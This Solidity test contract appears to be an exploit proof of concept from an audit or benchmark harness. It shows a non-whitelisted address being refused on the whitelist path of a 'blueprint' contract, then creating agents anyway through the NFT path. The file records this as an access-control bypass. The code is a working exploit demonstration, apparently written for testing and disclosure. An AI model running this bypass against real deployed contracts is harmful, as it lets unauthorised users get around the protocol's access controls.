// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L01_r1 is ExhibitHarness {
    address internal attacker;
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = address(0xB0B);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        nft.mint(attacker, 3);

        _attacker(attacker);
        _protocol(address(blueprint));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        // Whitelist path must revert for a non-whitelisted caller.
        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes memory whitelistData = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            pid1,
            "proposal",
            address(0),
            "url",
            1
        );
        vm.prank(attacker);
        (bool okWhitelist,) = address(blueprint).call(whitelistData);
        assertFalse(okWhitelist, "whitelist path should revert");

        // NFT path succeeds for the same non-whitelisted caller.
        bytes32 pid2 = bytes32(uint256(0x2222));
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(pid2, "proposal", address(0), "url", 2);
        assertTrue(reqId != bytes32(0), "agent not created");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), reqId, "request not recorded");

        // Record the access-control bypass for the harness.
        bytes32 pid3 = bytes32(uint256(0x3333));
        bytes memory nftData = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid3,
            "proposal",
            address(0),
            "url",
            3
        );
        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), nftData);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");
    }
}
